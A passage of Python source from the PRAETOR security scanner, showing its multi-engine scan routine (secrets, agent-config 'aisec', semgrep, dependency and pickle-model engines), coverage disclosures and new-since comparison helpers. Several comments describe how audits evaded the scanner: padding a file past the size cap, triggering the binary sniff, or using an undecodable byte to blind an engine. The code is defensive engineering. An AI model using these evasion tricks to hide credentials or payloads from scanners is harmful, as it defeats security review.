    secret_files = (
        core.walk_files(target, skip_dirs=wide_skip_dirs,
                        max_bytes=args.max_file_size, extra_excludes=args.exclude,
                        stats=secrets_walk_stats)
        if "secrets" in engines else []
    )
    _merge_drop_counters(scope_stats, secrets_walk_stats)
    aisec_walk_stats: dict = {"refused": {}}
    if "aisec" in engines:
        already = {sf.abspath for sf in scan_files}
        aisec_files = scan_files + [
            sf for sf in core.walk_files(
                target, skip_dirs=wide_skip_dirs,
                max_bytes=args.max_file_size, extra_excludes=args.exclude,
                admit=engine_aisec.is_agent_config_path, stats=aisec_walk_stats)
            if sf.abspath not in already
        ]
    else:
        aisec_files = scan_files
    _merge_drop_counters(scope_stats, aisec_walk_stats)
    # 🔴 A THIRD, DIFFERENTLY-SHAPED WALK FOR MODEL FILES ONLY -- mode="model"
    # on the SAME `core.walk_files`/`_consider_file` used above, not a second
    # implementation (see references/DESIGN-model-scanning.md §1.2). Gated
    # behind engine selection for the identical reason `secret_files` is: an
    # unconsumed enumeration is wasted cost (measured precedent: 111,605 files
    # walked to produce a number nothing consumed, above).
    #
    # `max_bytes` here is DELIBERATELY `core.DEFAULT_MODEL_MAX_ADMIT_BYTES`
    # (50 GB), NOT `args.max_file_size` (default 3 MB): a real checkpoint's
    # pickled object graph is KB-scale but the file on disk routinely runs
    # into the gigabytes (raw tensor storage this engine never opens), so the
    # operator's TEXT byte cap would reject essentially every real model file
    # from candidacy -- see design §1.2. The engine's OWN internal per-format
    # bounds (engine_model.py's MAX_RAW_PICKLE_BYTES_SCANNED etc.) are the
    # real scanning-cost controls, not this admission ceiling.
    model_walk_stats: dict = {"refused": {}}
    model_files = (
        core.walk_files(target, skip_dirs=scan_skip_dirs,
                        max_bytes=core.DEFAULT_MODEL_MAX_ADMIT_BYTES,
                        extra_excludes=args.exclude, mode="model", stats=model_walk_stats)
        if "model" in engines else []
    )
    _merge_drop_counters(scope_stats, model_walk_stats)
    refused = {}
    for walk_stats in (scope_stats, secrets_walk_stats, aisec_walk_stats, model_walk_stats):
        refused.update(walk_stats.get("refused") or {})

    # 🔴 THE WHOLE-SCAN MEASUREMENT, COMPUTED ONCE AND RECORDED.
    # `core.engines_that_measured`'s docstring states in capitals that a
    # per-engine trust check answers only half the question. SARIF's first
    # version re-derived the per-engine half in its own file and never asked the
    # other, so it reported `executionSuccessful: true` for a scan where
    # PRAETOR's own gate said "NOTHING WAS EXAMINED" and returned 3.
    #
    # One computation, read by everyone. A second consumer re-deriving a safety
    # question is how the two came to disagree.
    _walked_nothing = not (scan_files or secret_files or aisec_files or model_files)

    nul_text_files = {
        sf.abspath for sf in (scan_files + secret_files + aisec_files) if sf.contains_nul
    }
    _log(args.quiet, f"  enumerated {len(scan_files)} text file(s)"
                     f" ({len(secret_files)} for secrets, {len(aisec_files)} for aisec,"
                     f" {len(model_files)} for model)")

    # 🔴 --exclude MATCHING NOTHING IS INDISTINGUISHABLE FROM HAVING NOTHING TO
    # EXCLUDE, AND THE ONLY VISIBLE SYMPTOM WAS A TIMEOUT UNDER THE WRONG NAME.
    #
    # Measured 2026-08-24: a pattern that never fires (a shell mangled it, a typo,
    # a path-separator mismatch) produces the same silence as a pattern that
    # correctly matched zero files because there was nothing to remove. One is
    # ordinary; the other means every file the pattern was meant to skip got
    # scanned anyway, on a tree that can be tens of thousands of files larger
    # than the operator believes. This is that scope's mirror of the zero-files-
    # read floor below: an --exclude that did nothing is a blind spot, not a
    # clean result, and it stays silent otherwise.
    if args.exclude and scope_stats.get("excluded_by_pattern", 0) == 0 and (
            scope_stats.get("kept_code_files", 0) or scope_stats.get("skipped_code_files", 0)):
        sys.stderr.write(
            "praetor: WARNING -- --exclude was given %d pattern(s) but excluded 0 files.\n"
            "  Either there was genuinely nothing to exclude, or the pattern never matched --\n"
            "  a shell (Git Bash/MSYS path conversion is a known cause on Windows), a typo, or\n"
            "  a path-separator mismatch can all silently turn --exclude into a no-op. Verify\n"
            "  with the pattern against a real path before trusting the scan's scope.\n"
            % len(args.exclude))

    # 🔴 ONE UNDECODABLE FILE USED TO BLIND AN ENTIRE ENGINE.
    #
    # `core.read_text` raises on an invalid start byte, and that is the correct
    # design -- a `surrogateescape` fallback was added 2026-08-13 and REVERTED the
    # same day because it turned a LOUD failure into a SILENT MISS. That decision
    # stands and this does not touch it.
    #
    # What was wrong is the BLAST RADIUS. The engines read in a bare loop, so the
    # first unreadable file aborted the whole scan and the engine reported
    # `error` having examined nothing. Measured 2026-08-22 on a real container
    # image filesystem, 30,790 files:
    #     secrets -> error  "'utf-8' codec can't decode byte 0xb1 in position 81"
    #     aisec   -> error  "'utf-8' codec can't decode byte 0xff in position 163"
    # Two bytes, in two files, and nothing else in that tree was ever looked at.
    #
    # ⚠️ THE SILENCE IS THE DANGER, NOT THE SKIP. Recording the file and moving on
    # is only safe because `unreadable` is REPORTED and, below, DEGRADES the scan.
    # Returning "" without that record would be precisely the reverted fallback
    # wearing a different hat: engines reporting `ok` over files they never read.
    unreadable: list = []
    decode_gaps = {"secrets": [], "aisec": []}
    decode_seen = {"secrets": set(), "aisec": set()}
    open_gaps = []
    open_seen = set()
    reading_for = None

    def _rel_of(path):
        root = target if os.path.isdir(target) else (os.path.dirname(target) or target)
        try:
            return os.path.relpath(path, root).replace("\\", "/")
        except ValueError:
            return os.path.basename(path).replace("\\", "/")

    def read_text(path):
        try:
            return core.read_text(path, args.max_file_size)
        except Exception as exc:  # noqa -- the reason is recorded, not swallowed
            unreadable.append((path, f"{type(exc).__name__}: {exc}"[:160]))
            if reading_for in decode_gaps:
                entry = (_rel_of(path), type(exc).__name__)
                if entry not in decode_seen[reading_for]:
                    decode_seen[reading_for].add(entry)
                    decode_gaps[reading_for].append(entry)
            return ""

    # A SECOND, BINARY-FLAVORED accumulator for the model engine -- see
    # references/DESIGN-model-scanning.md §5.1. `core.read_bytes` already
    # catches `OSError` internally and returns `b""` (mirroring
    # `core.read_text`'s own OSError branch), so this wrapper's `except` is a
    # forward-compatible net for whatever `core.read_bytes` might someday need
    # to raise rather than swallow -- kept separate from `unreadable` (not
    # merged into it) so a model-engine read failure is never confused with a
    # text-decode failure in either the report or the degraded-scan gate.
    unreadable_binary: list = []

    def read_bytes(path, max_bytes):
        try:
            return core.read_bytes(path, max_bytes)
        except Exception as exc:  # noqa -- the reason is recorded, not swallowed
            unreadable_binary.append((path, f"{type(exc).__name__}: {exc}"[:160]))
            entry = (_rel_of(path), type(exc).__name__)
            if entry not in open_seen:
                open_seen.add(entry)
                open_gaps.append(entry)
            return b""

    def _status_after_reading(name, before, ok_detail, unreadable_list=None, verb="decoded"):
        """Record `name`'s status, refusing to say `ok` about a file it could not read.

        🔴 THE EXIT CODE IS THE GATE; THE STATUS IS WHAT A HUMAN READS. Isolating
        the decode failure per file is only half the job -- an engine that then
        reports `ok` is claiming work it did not do, which is the same lie one
        layer up and survives any exit-code-only assertion.
        `tests/test_suppression_is_not_attacker_controlled.py` pins this, and it
        caught exactly this regression in the first version of the isolation.

        `unreadable_list` defaults to the TEXT accumulator (`unreadable`) so
        every existing call site is unchanged; the model engine passes
        `unreadable_binary` and `verb="opened"` instead -- a model file that
        could not be read failed to OPEN, not to decode (there is no decode
        step for raw bytes).
        """
        src = unreadable if unreadable_list is None else unreadable_list
        missed = src[before:]
        if not missed:
            return {"status": "ok", "detail": ok_detail}
        first = os.path.relpath(missed[0][0], target)
        return {"status": "error",
                "detail": (f"{len(missed)} file(s) could not be {verb} and were NOT "
                           f"scanned (first: {first}: {missed[0][1]}); "
                           f"the rest of the tree was scanned -- {ok_detail}")}

    all_findings = []
    engine_meta = {}
    semgrep_version = None

    # -- secrets --------------------------------------------------------------
    secrets_raised = False
    if "secrets" in engines:
        _log(args.quiet, "  [secrets] scanning...")
        try:
            reading_for = "secrets"
            _unread_before = len(unreadable)
            fs = engine_secrets.scan(secret_files, read_text)
            all_findings.extend(fs)
            engine_meta["secrets"] = _status_after_reading(
                "secrets", _unread_before,
                f"{len(fs)} raw finding(s); provider patterns + entropy + base64-unwrap")
        except Exception as e:  # noqa
            secrets_raised = True
            engine_meta["secrets"] = {"status": "error", "detail": f"{e}"}
        finally:
            reading_for = None
    else:
        engine_meta["secrets"] = {"status": "disabled", "detail": "not selected"}

    # -- aisec ----------------------------------------------------------------
    aisec_raised = False
    if "aisec" in engines:
        _log(args.quiet, "  [aisec] scanning...")
        try:
            reading_for = "aisec"
            _unread_before = len(unreadable)
            trusted_allowlist_root = os.path.dirname(os.path.abspath(RULES_DIR))
            flag_allowlist_path = (
                os.path.join(RULES_DIR, "aisec-flag-allowlist.json")
                if os.path.realpath(target) == os.path.realpath(trusted_allowlist_root)
                and trusted_allowlist_root != HERE    # installed: not PRAETOR's own tree
                else None
            )
            fs = engine_aisec.scan(
                aisec_files, read_text,
                flag_allowlist_path=flag_allowlist_path,
                flag_allowlist_root=trusted_allowlist_root,
            )
            all_findings.extend(fs)
            engine_meta["aisec"] = _status_after_reading(
                "aisec", _unread_before,
                f"{len(fs)} raw finding(s); injection/unicode/exfil/hooks/bypass")
        except Exception as e:  # noqa
            aisec_raised = True
            engine_meta["aisec"] = {"status": "error", "detail": f"{e}"}
        finally:
            reading_for = None
    else:
        engine_meta["aisec"] = {"status": "disabled", "detail": "not selected"}

    # -- sast (semgrep) -------------------------------------------------------
    sast_run_gaps = None
    coverage = None
    if "sast" in engines:
        sast_timeout = (
            args.semgrep_timeout
            if args.semgrep_timeout > 0
            else engine_sast._SEMGREP_TIMEOUT
        )
        # By content and not by name, and of every size: one that is too large for the
        # scan must be named, not dropped here.
        scripts = core.walk_files(
            target, skip_dirs=scan_skip_dirs, max_bytes=sys.maxsize,
            extra_excludes=args.exclude, mode="script")
        sast_deadline = engine_sast._monotonic() + sast_timeout
        try:
            coverage = engine_sast.language_coverage(
                scan_files, BUNDLED_SEMGREP,
                scripts=scripts,
                target=target,
                extra_configs=args.semgrep_config,
                use_registry=not args.no_registry,
                prefer=args.semgrep_runtime,
                wsl_distro=args.wsl_distro,
                timeout=sast_timeout,
                deadline=sast_deadline,
            )
        except engine_sast.RulesetRuntimeUnavailable as e:
            coverage = None
            engine_meta["sast"] = {
                "status": core.ENGINE_UNAVAILABLE,
                "detail": str(e),
            }
        except engine_sast.RulesetEligibilityError as e:
            coverage = None
            engine_meta["sast"] = {"status": "error", "detail": str(e)}
        except Exception as e:  # noqa
            coverage = None
            engine_meta["sast"] = {
                "status": "error",
                "detail": f"could not derive SAST eligibility: {e}",
            }
        coverage_evidence = engine_sast.coverage_detail(coverage) if coverage else ""
        only_uncovered = bool(
            coverage and coverage["detected"] and not coverage["covered"]
        )
        if coverage:
            semgrep_version = coverage.get("runtime_version")
            _log(args.quiet, "  [sast] running semgrep...")
            try:
                res = engine_sast.run(
                    target, BUNDLED_SEMGREP,
                    use_registry=not args.no_registry,
                    extra_configs=args.semgrep_config,
                    prefer=args.semgrep_runtime, wsl_distro=args.wsl_distro,
                    excludes=args.exclude,
                    enumerated_code_files=coverage.get(
                        "expected_files", coverage["eligible_files"]),
                    eligible_paths=coverage.get("eligible_paths", ()),
                    scripts=coverage.get("scripts"),
                    unread=coverage.get("unread", ()),
                    filter_only=coverage.get("filter_only", ()),
                    # The SAME skip set the walker used. Passing it rather than
                    # letting the engine re-read the constant is what keeps the two
                    # components agreeing about scope under --no-default-skips.
                    skip_dirs=scan_skip_dirs,
                    honor_inline_ignores=bool(args.honor_inline_ignores),
                    # Coverage resolution and the scan share this one effective
                    # operator budget (CLI override, environment, or default).
                    timeout=sast_timeout,
                    deadline=sast_deadline,
                )
                all_findings.extend(res["findings"])
                if "gaps" in res:
                    sast_run_gaps = list(res["gaps"])
                semgrep_version = res.get("version") or semgrep_version
                detail = f"{res['detail']} ({len(res['findings'])} finding(s)) via {res['runtime']}"
                if coverage_evidence:
                    detail = f"{detail}; {coverage_evidence}"
                if coverage.get("metadata_error"):
                    # Which files semgrep takes is not known, so a gap named from
                    # that is no measurement. The findings above stay.
                    engine_meta["sast"] = {"status": core.ENGINE_ERROR, "detail": detail}
                elif only_uncovered and res["status"] == core.ENGINE_OK:
                    # Generic or path-filtered optional rules may add findings,
                    # but cannot establish language coverage. Keep the named gap.
                    engine_meta["sast"] = {
                        "status": core.ENGINE_NO_COVERAGE,
                        "detail": coverage_evidence,
                    }
                else:
                    engine_meta["sast"] = {"status": res["status"], "detail": detail}
                if coverage["eligible_files"] and "scanned_file_count" in res:
                    engine_meta["sast"]["scanned_file_count"] = res["scanned_file_count"]
            except Exception as e:  # noqa
                sast_run_gaps = None
                detail = f"{e}"
                if coverage_evidence:
                    detail = f"{detail}; {coverage_evidence}"
                engine_meta["sast"] = {"status": "error", "detail": detail}
        # Here and not where a text is made: each report and each message reads this one.
        engine_meta["sast"]["detail"] = engine_sast.hide_config_secrets(
            engine_meta["sast"]["detail"], args.semgrep_config)
    else:
        engine_meta["sast"] = {"status": "disabled", "detail": "not selected"}

    # -- sca ------------------------------------------------------------------
    if "sca" in engines:
        _log(args.quiet, "  [sca] scanning dependencies...")
        try:
            res = engine_sca.run(target, backend=args.sca_backend, excludes=args.exclude)
            all_findings.extend(res["findings"])
            engine_meta["sca"] = {"status": res["status"],
                                  "detail": f"{res['detail']} ({len(res['findings'])} finding(s))"}
        except Exception as e:  # noqa
            engine_meta["sca"] = {"status": "error", "detail": f"{e}"}
    else:
        engine_meta["sca"] = {"status": "disabled", "detail": "not selected"}

    # -- model ------------------------------------------------------------------
    # Pickle-opcode disassembly (pickletools.genops() only -- see engine_model.py's
    # own header for the never-execute argument). `not-applicable` mirrors how
    # `sca` reports "no dependency manifests": no model-shaped files existing in
    # the TARGET is a property of what was scanned, not something unmeasured --
    # see references/DESIGN-model-scanning.md §5.2, confirmed against
    # report.py's _STATUS_MARKS (ENGINE_NOT_APPLICABLE renders "[n/a]" and sits in
    # both GATE_TRUSTED_STATUSES and NON_MALFUNCTION_STATUSES).
    model_raised = False
    if "model" in engines:
        if not model_files:
            engine_meta["model"] = {"status": "not-applicable",
                                    "detail": "no model-shaped file (.pt/.pth/.ckpt/.pkl/.npy/"
                                              ".npz/.h5/.hdf5/.keras/.bin/.joblib/.dill/"
                                              ".safetensors) found in target"}
        else:
            _log(args.quiet, "  [model] scanning serialized-model files...")
            try:
                _unread_before = len(unreadable_binary)
                fs = engine_model.scan(model_files, read_bytes)
                all_findings.extend(fs)
                engine_meta["model"] = _status_after_reading(
                    "model", _unread_before,
                    f"{len(fs)} raw finding(s); pickle-opcode disassembly via pickletools.genops "
                    "(never pickle.load)",
                    unreadable_list=unreadable_binary, verb="opened")
            except Exception as e:  # noqa
                model_raised = True
                engine_meta["model"] = {"status": "error", "detail": f"{e}"}
    else:
        engine_meta["model"] = {"status": "disabled", "detail": "not selected"}

    # -- inline suppression ---------------------------------------------------
    # Count findings whose flagged line carries an in-source ignore marker
    # (# nosec / # nosemgrep / # praetor:ignore, and // variants). The scanned
    # tree writes those comments, so they filter a finding only when the
    # operator passed --honor-inline-ignores. Without that flag the finding
    # stays active. Filtered findings keep a stated reason -- never silently
    # dropped.
    # 🔴 DISCLOSE EVERY FILE THE WALKER REFUSED FOR SIZE. A breaker audit padded
    # a source file past --max-file-size and PRAETOR reported a complete, clean
    # scan over a live-shaped credential: the drop left no trace in the text
    # report, the JSON, or any stat, and one remaining small file kept the
    # whole-tree floor quiet. The cap stays; the silence does not.
    #
    # ⚠️ Reported at INFO, in the COVERAGE category, exactly like the other
    # coverage notes -- NOT raised to a gating severity. A repository with a
    # large asset has not done anything wrong, and a cap that failed builds
    # would be turned off, which is worse than one that reports. Gating on
    # reduced coverage is the operator's decision, and `--allow-degraded`
    # already exists for it.
    # 🔴 THERE ARE THREE WAYS THE WALKER DISCARDS A WHOLE FILE, and the first
    # version of this block disclosed one of them, on one of four walks. Two
    # independent audits demonstrated the same clean-looking scan over a
    # live-shaped credential through the two it missed.
    #
    # ⚠️ Reported at INFO in the COVERAGE category, exactly like the other
    # coverage notes -- NOT raised to a gating severity. A repository with a
    # large asset or a real binary has done nothing wrong, and a cap that failed
    # builds would be switched off, which is worse than one that reports.
    # Gating on reduced coverage is the operator's decision; --allow-degraded
    # and --fail-on INFO already exist for it.
    for key, rule_id, title, cap_text, remedy in (
        ("oversize", "file-too-large-skipped",
         "File(s) skipped: larger than the size cap",
         f"exceeded --max-file-size ({args.max_file_size} bytes)",
         "Raise --max-file-size, or scan the oversized files separately, if their content matters."),
        ("binary", "binary-file-skipped",
         "File(s) skipped: judged binary by the content sniff",
         "were judged binary (more than 30% control characters in the first 4 KB)",
         "If one of these is really text, re-encode it; the ratio that classified it is chosen by the scanned tree."),
        ("unstattable", "unstattable-file-skipped",
         "File(s) skipped: could not be measured",
         "could not be stat()ed",
         "Check permissions and path length, then re-run."),
    ):
        count = scope_stats.get(f"{key}_files", 0)
        if not count:
            continue
        examples = scope_stats.get(f"{key}_examples", [])
        shown = ", ".join(f"{rel} ({detail})" for rel, detail in examples[:5])
        more = f" (+{count - len(examples)} more not listed)" if count > len(examples) else ""
        all_findings.append(core.Finding(
            engine="praetor", rule_id=rule_id, title=title,
            severity=core.Severity.INFO, confidence=core.Confidence.HIGH,
            file=".", line=1, category="COVERAGE",
            description=(
                f"{count} file record(s) {cap_text} and were NOT scanned by any engine. "
                "Nothing was examined in them, so no finding from them can appear "
                "above -- and their absence is not evidence they are clean. "
                "⚠️ The walks overlap, so one file refused by two of them is counted "
                "twice; this is a count of REFUSALS, not of distinct files."
            ),
            snippet=f"{key}_refusals={count}; examples: {shown}{more}",
            fix=remedy,
        ))

    # 🔴 CROSS-FILE ANALYSIS, AND IT RUNS BEFORE THE SUPPRESSION PASSES ON
    # PURPOSE. Its findings are subject to the same filters as any other, and it
    # must not be able to smuggle a finding past them.
    #
    # ADD-ONLY: it constructs findings and touches nothing existing. A cross-file
    # pass that could suppress would have a whole-repository blast radius.
    if "aisec" in engines:
        def _payload_reason(value):
            """Reuse `aisec`'s OWN exfil table rather than a second rule list.

            Two tables describing "dangerous string" would drift, and the one in
            this file would be the one nobody remembered to update."""
            for rule_id, title, rx, *_rest in engine_aisec.EXFIL:
                if rx.search(value):
                    return f"matches `{rule_id}` ({title.lower()})"
            return None

        reading_for = "aisec"
        _cf_findings, _cf_note = crossfile.analyse(
            aisec_files, read_text, _payload_reason)
        reading_for = None
        all_findings.extend(_cf_findings)
        if _cf_note:
            all_findings.append(core.Finding(
                engine="aisec", rule_id="crossfile-cap-reached",
                title="Cross-file analysis did not cover every file",
                severity=core.Severity.INFO, confidence=core.Confidence.HIGH,
                file=".", line=1, category="COVERAGE",
                description=_cf_note + ". A payload split into a file beyond the "
                            "cap would not be joined to its use.",
                snippet=_cf_note,
                fix="Scan a narrower subtree, or raise crossfile.MAX_FILES.",
            ))

    marker_findings = _apply_inline_ignores(
        all_findings, target, read_text, honor=bool(args.honor_inline_ignores))
    _apply_lexical_context(all_findings, target, read_text)
    _apply_injection_exemplar(all_findings, target, read_text)
    _apply_prohibition(all_findings, target, read_text)
    _apply_reachability(all_findings, target, read_text)

    # Identities must be taken before the merge: interpret rewrites the survivor.
    ids = None
    if identities:
        cache = {}

        def read_raw(path):
            try:
                with core.open_regular(path) as fh:
                    return fh.read()
            except OSError:
                return None

        ids = [interpret.finding_identity(f, target, read_raw, cache)
               for f in all_findings]

    # -- interpretation -------------------------------------------------------
    _log(args.quiet, "  interpreting (dedup + rank + FP filter)...")
    result = interpret.interpret(all_findings)

    gaps = {}
    for name, status, _detail in core.engine_blind_spots(engine_meta):
        state = status or "?"
        named = []
        if name in ("secrets", "aisec"):
            if (name == "secrets" and secrets_raised) or (name == "aisec" and aisec_raised):
                named = [(None, "error")]
            else:
                named = list(decode_gaps.get(name) or [])
        elif name == "model":
            named = [(None, "error")] if model_raised else list(open_gaps)
        elif name == "sast":
            # No run, a raise after the scan, and no-coverage with an empty
            # run list, all become (None, state) from the None or empty path.
            if ((coverage and coverage.get("metadata_error"))
                    or sast_run_gaps is None):
                named = [(None, state)]
            else:
                named = list(sast_run_gaps)
        elif name == "sca":
            named = [(None, state)]
        if not named:
            named = [(None, state)]
        gaps[name] = named

    # Provenance: the caller's word first, then the target's own files, then
    # nothing. Absent keys mean "not known", never "not applicable".
    _prov = dict(core.git_provenance(target))
    if args.commit:
        _prov["commit"] = args.commit
    if args.repo:
        _prov["repo"] = args.repo
    _prov["provenance_source"] = (
        "caller" if (args.commit or args.repo)
        else ("target-git-files" if _prov else "none")
    )

    meta = {
        "target": target,
        "timestamp": report.now_iso(),
        "version": VERSION,
        # For a dashboard plotting findings against commits rather than against
        # wall-clock. `provenance_source` says WHERE this came from, because a
        # value read from the scanned tree is target-controlled and a value from
        # CI is not -- a consumer that treats them alike has lost that
        # distinction silently.
        "provenance": _prov,
        "duration_seconds": round(time.monotonic() - _scan_started, 3),
        "file_count": len(scan_files),
        # 🔴 WHAT THE WALKER REFUSED, reported rather than dropped. A reviewer can
        # now see "2 files read, 78 code files skipped in dist/" instead of a bare
        # zero-findings result that looks identical to a real clean scan.
        "scope": {
            "skipped_dirs": dict(sorted(scope_stats.get("skipped_dirs", {}).items())),
            "skipped_code_files": scope_stats.get("skipped_code_files", 0),
            "kept_code_files": scope_stats.get("kept_code_files", 0),
            # A file over --max-file-size used to leave no record at all, which
            # let padding a source file past the cap hide it from a scan that
            # then reported itself complete. The count is exact; the examples
            # are a bounded sample -- see core._consider_file.
            "oversize_files": scope_stats.get("oversize_files", 0),
            "oversize_examples": [
                {"file": rel, "bytes": size}
                for rel, size in scope_stats.get("oversize_examples", [])
            ],
            # The other two whole-file drop paths, reported for the same reason.
            # Counts are REFUSALS across four overlapping walks, not distinct
            # files -- an over-count errs toward disclosure.
            "binary_files": scope_stats.get("binary_files", 0),
            "binary_examples": [
                {"file": rel, "bytes": size}
                for rel, size in scope_stats.get("binary_examples", [])
            ],
            "unstattable_files": scope_stats.get("unstattable_files", 0),
            "unstattable_examples": [
                {"file": rel, "error": why}
                for rel, why in scope_stats.get("unstattable_examples", [])
            ],
            "max_file_size": args.max_file_size,
            # Read by the SARIF emitter so it cannot disagree with the gate.
            "walked_nothing": _walked_nothing,
            "default_skips_disabled": bool(args.no_default_skips) or compare_walk,
            # Files an engine asked for and could not decode. Reported so the
            # skip is never silent; see the unreadable floor below.
            "unreadable_files": len(unreadable),
            "unreadable_sample": [
                {"file": os.path.relpath(p, target).replace("\\", "/"), "error": why}
                for p, why in unreadable[:5]
            ],
            # Same discipline, BINARY-flavored: model files the engine could not
            # open at all (permissions, a race with the walker). Kept as its own
            # field rather than merged into `unreadable_files` -- see
            # `unreadable_binary`'s own definition above for why the two
            # accumulators must never be confused with each other.
            "unreadable_binary_files": len(unreadable_binary),
        },
        # None, not 0, when secrets did not run: "the engine read nothing" and
        # "the engine was not asked" are different facts, and reporting 0 for the
        # second is the same one-word-two-facts defect as `unavailable` was.
        "secret_file_count": (len(secret_files) if "secrets" in engines else None),
        "model_file_count": (len(model_files) if "model" in engines else None),
        "nul_text_file_count": len(nul_text_files),
        "engines": engine_meta,
        # Structured evidence of the Semgrep binary/image that established SAST
        # findings and coverage. None means SAST did not identify a runtime.
        "semgrep_version": semgrep_version,
        "min_severity": args.min_severity,
        # Always present, including when the count is 0. `honored` records
        # whether --honor-inline-ignores was given; `marker_findings` counts
        # raw findings (before de-duplication) whose flagged line carried a
        # marker, whether or not those markers were allowed to filter.
        "inline_ignores": {
            "honored": bool(args.honor_inline_ignores),
            "marker_findings": marker_findings,
        },
        "compare": None,
    }

    return TreeScan(
        result=result,
        raw_findings=all_findings,
        meta=meta,
        engine_meta=engine_meta,
        scope_stats=scope_stats,
        walked_nothing=_walked_nothing,
        file_count=len(scan_files),
        unreadable=unreadable,
        unreadable_binary=unreadable_binary,
        refused=refused,
        gaps=gaps,
        identities=ids,
    )


def _file_in_scan(scan, rel):
    target = os.path.abspath(scan.meta["target"])
    if os.path.isdir(target):
        return os.path.join(target, rel.replace("/", os.sep))
    return target


class _SameFiles:
    """Compare each pair of paths at most once in a run."""

    def __init__(self):
        self._seen = {}

    def __call__(self, left, right):
        key = (left, right)
        hit = self._seen.get(key)
        if hit is None:
            hit = core.same_regular_file(left, right)
            self._seen[key] = hit
        return hit


def _walk_refusals(target):
    """Relative paths the compare walk could not treat as ordinary entries.

    Links are not followed. Only `.git` is left out, at the top and below.
    A folder with a backslash in its name is listed and not entered. The
    test is on the name: a joined path holds `\\` on Windows even when no
    name does. A folder that cannot be listed is recorded too.
    """
    target = os.path.abspath(target)
    found = []
    if os.path.islink(target) or not os.path.isdir(target):
        return found

    def onerror(err):
        name = getattr(err, "filename", None) or ""
        if not name:
            return
        try:
            rel = os.path.relpath(name, target)
        except ValueError:
            rel = name
        shown = rel.replace("\\", "/")
        if shown == ".git" or shown.startswith(".git/"):
            return
        found.append((rel, "folder-not-listed"))

    for root, dirs, files in os.walk(target, followlinks=False, onerror=onerror):
        dirs[:] = [name for name in dirs if name != ".git"]
        kept = []
        for name in dirs:
            if "\\" in name:
                found.append((os.path.relpath(os.path.join(root, name), target),
                              "backslash-in-name"))
            else:
                kept.append(name)
        dirs[:] = kept
        for name in files:
            if "\\" in name:
                found.append((os.path.relpath(os.path.join(root, name), target),
                              "backslash-in-name"))
    return sorted(set(found))


def _new_refused(head, bases, same=None):
    """Sorted (path, kind) of head refusals that no base still holds unchanged."""
    same = same or core.same_regular_file
    found = []
    for path, kind in head.refused.items():
        old = False
        for base in bases or ():
            if base.refused.get(path) == kind:
                if same(_file_in_scan(head, path), _file_in_scan(base, path)):
                    old = True
                    break
        if not old:
            found.append((path, kind))
    return sorted(found)


def _named(paths):
    items = [str(p) for p in list(paths)]
    shown = items[:20]
    extra = len(items) - len(shown)
    text = ", ".join(shown)
    if extra > 0:
        text += f" and {extra} more"
    return text


def _folder_or_link(path):
    if path == "":
        return "empty"
    # A trailing slash makes islink follow the target, so strip it first.
    trimmed = path.rstrip("/\\") or path
    if (os.path.islink(path) or os.path.islink(trimmed)
            or os.path.islink(os.path.abspath(trimmed))):
        return "link"
    if not os.path.isdir(path):
        return "missing"
    return ""


def _lies_inside(inner, outer):
    inner, outer = os.path.realpath(inner), os.path.realpath(outer)
    if inner == outer:
        return True
    try:
        return os.path.commonpath([inner, outer]) == outer
    except ValueError:
        return False


def _new_since_usage_error(args, target):
    if args.exclude:
        return "praetor: --new-since cannot be used with --exclude\n"
    if args.allow_degraded:
        return "praetor: --new-since cannot be used with --allow-degraded\n"
    if args.honor_inline_ignores:
        return "praetor: --new-since cannot be used with --honor-inline-ignores\n"
    why = _folder_or_link(args.target if args.target else target)
    if why == "link":
        return "praetor: --new-since needs a real folder as the target, not a link\n"
    if why:
        return "praetor: --new-since needs an existing folder as the target\n"
    for base in args.new_since:
        if base == "":
            return "praetor: --new-since was given an empty folder name\n"
        why = _folder_or_link(base)
        if why == "link":
            return f"praetor: --new-since base is a link: {base}\n"
        if why:
            return f"praetor: --new-since base is not an existing folder: {base}\n"
        if _lies_inside(base, target) or _lies_inside(target, base):
            return ("praetor: --new-since base and target must be separate folders; "
                    "one must not be the other or lie inside it\n")
    return ""


def _rel_unread(scan):
    target = scan.meta["target"]
    found = []
    seen = set()
    for path, _why in list(scan.unreadable) + list(scan.unreadable_binary):
        try:
            rel = os.path.relpath(path, target).replace("\\", "/")
        except ValueError:
            rel = os.path.basename(path).replace("\\", "/")
        if rel in seen:
            continue
        seen.add(rel)
        found.append(rel)
    return found


def _unread_is_old(head, bases, rel, unread_in_base, same):
    head_path = _file_in_scan(head, rel)
    for base, held in zip(bases, unread_in_base):
        if rel not in held:
            continue
        if same(head_path, _file_in_scan(base, rel)):
            return True
    return False


def _engine_blind_in_a_base(bases, name):
    for base in bases:
        blind = {n for n, _s, _d in core.engine_blind_spots(base.engine_meta)}
        if name not in blind:
            continue
        if any(path is None for path, _kind in (base.gaps.get(name) or ())):
            return True
    return False


def _file_changed_against_a_base(head, bases, rel, same):
    if not rel or rel == ".":
        return False
    head_path = _file_in_scan(head, rel)
    for base in bases:
        if not same(head_path, _file_in_scan(base, rel)):
            return True
    return False


def _gap_is_old(head, bases, path, kind, held, same):
    if path is None:
        return False
    for base, pairs in zip(bases, held):
        if (path, kind) in pairs and same(
                _file_in_scan(head, path), _file_in_scan(base, path)):
            return True
    return False


# These say that a file was not examined or that its examination stopped early.
_UNEXAMINED_RULES = (
    "mcp-manifest-unparsed",
    "model-scan-unrecognized-format",
    "model-scan-opcode-budget-exceeded",
    "model-scan-zip-bomb-guard-triggered",
)
# These are normal in lock files, data files and minified files.
_PARTIAL_READ_RULES = (
    "aisec-decode-budget-exceeded",
    "aisec-long-line-skip",
    "secrets-long-line-skip",
    "crossfile-cap-reached",
    "model-unknown-global-import-cap-exceeded",
    "model-scan-hdf5-heuristic-only",
)


def _notes_for_rules(scan, rules):
    """(file, rule_id) from raw findings, so a filter cannot hide the note."""
    found = []
    seen = set()
    for finding in scan.raw_findings or ():
        rule = getattr(finding, "rule_id", "")
        if rule not in rules:
            continue
        path = finding.file or ""
        pair = (path, rule)
        if pair in seen:
            continue
        seen.add(pair)
        found.append(pair)
    return found


def _note_is_old(head, bases, path, rule, held, same):
    if not path or path == ".":
        for pairs in held:
            if (path, rule) in pairs:
                return True
        return False
    head_path = _file_in_scan(head, path)
    for base, pairs in zip(bases or (), held):
        if (path, rule) not in pairs:
            continue
        if same(head_path, _file_in_scan(base, path)):
            return True
    return False


def _split_notes(head, bases, rules, same):
    held = [set(_notes_for_rules(base, rules)) for base in (bases or ())]
    fresh, aged = [], []
    for path, rule in _notes_for_rules(head, rules):
        if _note_is_old(head, bases, path, rule, held, same):
            aged.append((path, rule))
        else:
            fresh.append((path, rule))
    return fresh, aged


